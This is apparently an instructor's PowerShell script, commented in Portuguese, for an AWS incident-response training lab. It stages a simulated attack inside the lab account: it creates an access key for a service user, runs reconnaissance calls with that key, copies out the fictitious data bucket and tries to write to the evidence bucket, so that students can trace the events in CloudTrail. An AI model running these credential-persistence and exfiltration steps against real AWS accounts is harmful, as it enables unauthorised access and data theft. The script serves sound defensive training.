# =============================================================================
# simular-ataque.ps1: gera rastros REAIS de ataque na conta AWS do laboratório
# -----------------------------------------------------------------------------
# Uso exclusivo do INSTRUTOR, depois do `terraform apply` e antes da aula.
#
# O que faz (tudo dentro da conta de treinamento, contra recursos do lab):
#   1. Cria uma chave de acesso para o usuário svc-backup-prod
#      (CreateAccessKey real no CloudTrail: a "persistência" do atacante)
#   2. Usa essa chave para reconhecimento: GetCallerIdentity, ListBuckets,
#      e tentativas negadas de ListUsers e DescribeInstances (AccessDenied)
#   3. Exfiltra os dados fictícios do bucket de dados (GetObject, que só
#      aparece nos eventos de dados do CloudTrail)
#   4. Tenta gravar no bucket de evidências (AccessDenied: o atacante tentando
#      apagar ou sujar a prova)
#
# O segredo da chave nunca é impresso nem gravado em disco: fica só em
# variáveis de ambiente deste processo e é limpo no final.
#
# Observação para o gabarito: o sourceIPAddress destes eventos será o IP
# público da máquina do instrutor, que faz o papel do atacante.
#
# Funciona no Windows PowerShell 5.1 e no PowerShell 7 (Windows, Linux, macOS).
# =============================================================================
param(
    [string]$TerraformDir = (Join-Path $PSScriptRoot "..\terraform"),
    [string]$User = "svc-backup-prod"
)

$ErrorActionPreference = "Stop"

# Executa o AWS CLI sem que o stderr de um AccessDenied (esperado) derrube o script
function Invoke-Aws {
    param([string[]]$AwsArgs)
    $prev = $ErrorActionPreference
    $ErrorActionPreference = "Continue"
    $saida = & aws @AwsArgs 2>&1 | Out-String
    $codigo = $LASTEXITCODE
    $ErrorActionPreference = $prev
    return [pscustomobject]@{ Codigo = $codigo; Saida = $saida.Trim() }
}

function Write-Passo($texto) { Write-Host "`n==> $texto" -ForegroundColor Cyan }

# ------ Lê as saídas do Terraform --------------------------------------------
Write-Passo "Lendo saídas do Terraform em $TerraformDir"
Push-Location $TerraformDir
try { $tf = terraform output -json | Out-String | ConvertFrom-Json }
finally { Pop-Location }

$REGION    = $tf.region.value
$DATA      = $tf.data_bucket.value
$EVIDENCE  = $tf.evidence_bucket.value
if (-not $DATA) { throw "Não achei data_bucket nas saídas. O terraform apply foi feito com esta versão do lab?" }

$inicio = (Get-Date).ToUniversalTime()
Write-Host "   Região: $REGION | Bucket de dados: $DATA"

# ------ 1) Persistência: chave de acesso nova --------------------------------
Write-Passo "[1/4] Criando chave de acesso para $User (CreateAccessKey)"
$existentes = aws iam list-access-keys --user-name $User --query "AccessKeyMetadata[].AccessKeyId" --output text
if ($existentes -and $existentes -ne "None" -and (($existentes -split "\s+").Count -ge 2)) {
    throw "$User já tem 2 chaves (limite da AWS). Apague uma ou rode terraform destroy/apply."
}
$chave = aws iam create-access-key --user-name $User --output json | Out-String | ConvertFrom-Json
$keyId = $chave.AccessKey.AccessKeyId
Write-Host "   Chave criada: $keyId (o segredo não é exibido)"

# Guarda o ambiente atual e passa a agir como o atacante
$guardados = @{}
foreach ($v in "AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY", "AWS_SESSION_TOKEN", "AWS_PROFILE", "AWS_DEFAULT_REGION") {
    $guardados[$v] = [Environment]::GetEnvironmentVariable($v, "Process")
}
$tmp = Join-Path ([IO.Path]::GetTempPath()) ("lab-exfil-" + [guid]::NewGuid().ToString("N"))

try {
    [Environment]::SetEnvironmentVariable("AWS_PROFILE", $null, "Process")
    [Environment]::SetEnvironmentVariable("AWS_SESSION_TOKEN", $null, "Process")
    $env:AWS_ACCESS_KEY_ID     = $keyId
    $env:AWS_SECRET_ACCESS_KEY = $chave.AccessKey.SecretAccessKey
    $env:AWS_DEFAULT_REGION    = $REGION
    $chave = $null

    # Uma chave nova leva alguns segundos para valer em todas as regiões
    Write-Host "   Aguardando a chave propagar..."
    $ok = $false
    for ($i = 1; $i -le 12 -and -not $ok; $i++) {
        Start-Sleep -Seconds 5
        $ok = (Invoke-Aws @("sts", "get-caller-identity", "--output", "json")).Codigo -eq 0
    }
    if (-not $ok) { throw "A chave não ficou válida em 60 s. Tente de novo em instantes." }

    # ------ 2) Reconhecimento ------------------------------------------------
    Write-Passo "[2/4] Reconhecimento com a chave do atacante"
    $r = Invoke-Aws @("sts", "get-caller-identity", "--output", "json")
    Write-Host "   GetCallerIdentity: ok"
    $r = Invoke-Aws @("s3api", "list-buckets", "--query", "Buckets[].Name", "--output", "text")
    Write-Host "   ListBuckets: $(if ($r.Codigo -eq 0) { 'ok' } else { 'falhou' })"
    foreach ($tentativa in @(
            @("iam", "list-users"),
            @("ec2", "describe-instances", "--region", $REGION),
            @("iam", "list-attached-user-policies", "--user-name", $User))) {
        $r = Invoke-Aws $tentativa
        $nome = ($tentativa[0..1] -join " ")
        Write-Host "   $($nome): $(if ($r.Codigo -eq 0) { 'ok' } else { 'AccessDenied (esperado)' })"
    }

    # ------ 3) Exfiltração ---------------------------------------------------
    Write-Passo "[3/4] Exfiltrando o bucket de dados (GetObject)"
    New-Item -ItemType Directory -Force -Path $tmp | Out-Null
    $r = Invoke-Aws @("s3", "ls", "s3://$DATA", "--recursive")
    Write-Host $r.Saida
    # Até 3 tentativas: uma falha de DNS ou rede local impede a cópia de chegar
    # à AWS, e aí não fica nenhum GetObject no CloudTrail.
    for ($t = 1; $t -le 3; $t++) {
        $r = Invoke-Aws @("s3", "cp", "s3://$DATA", $tmp, "--recursive", "--only-show-errors")
        if ($r.Codigo -eq 0) { break }
        Start-Sleep -Seconds 5
    }
    if ($r.Codigo -ne 0) { Write-Host "   Falha na cópia: $($r.Saida)" -ForegroundColor Yellow }
    $baixados = (Get-ChildItem -Recurse -File $tmp | Measure-Object).Count
    Write-Host "   Arquivos copiados: $baixados (apagados da máquina local ao final)"

    # ------ 4) Tentativa de mexer na evidência -------------------------------
    Write-Passo "[4/4] Tentando gravar no bucket de evidências"
    $isca = Join-Path $tmp "limpeza.txt"
    Set-Content -Path $isca -Value "LAB-ARTIFACT: tentativa do atacante" -Encoding ASCII
    $r = Invoke-Aws @("s3", "cp", $isca, "s3://$EVIDENCE/memoria/limpeza.txt")
    Write-Host "   PutObject em evidências: $(if ($r.Codigo -eq 0) { 'ATENÇÃO: gravou (revise as permissões)' } else { 'AccessDenied (esperado)' })"
}
finally {
    foreach ($v in $guardados.Keys) {
        [Environment]::SetEnvironmentVariable($v, $guardados[$v], "Process")
    }
    if (Test-Path $tmp) { Remove-Item -Recurse -Force $tmp }
}

$fim = (Get-Date).ToUniversalTime()
Write-Host "`nAtaque simulado concluído." -ForegroundColor Green
Write-Host "   Janela (UTC): $($inicio.ToString('yyyy-MM-ddTHH:mm:ssZ')) a $($fim.ToString('yyyy-MM-ddTHH:mm:ssZ'))"
Write-Host "   Chave usada : $keyId (fica ativa como IOC; o destruir-lab.ps1 apaga)"
Write-Host "   Eventos de gerenciamento aparecem no Event history em até ~5 min."
Write-Host "   Eventos de dados (GetObject) só existem nos arquivos do trail no S3,"
Write-Host "   entregues em ~5 a 15 min. Use coleta/*/04-coleta-nuvem para buscá-los."
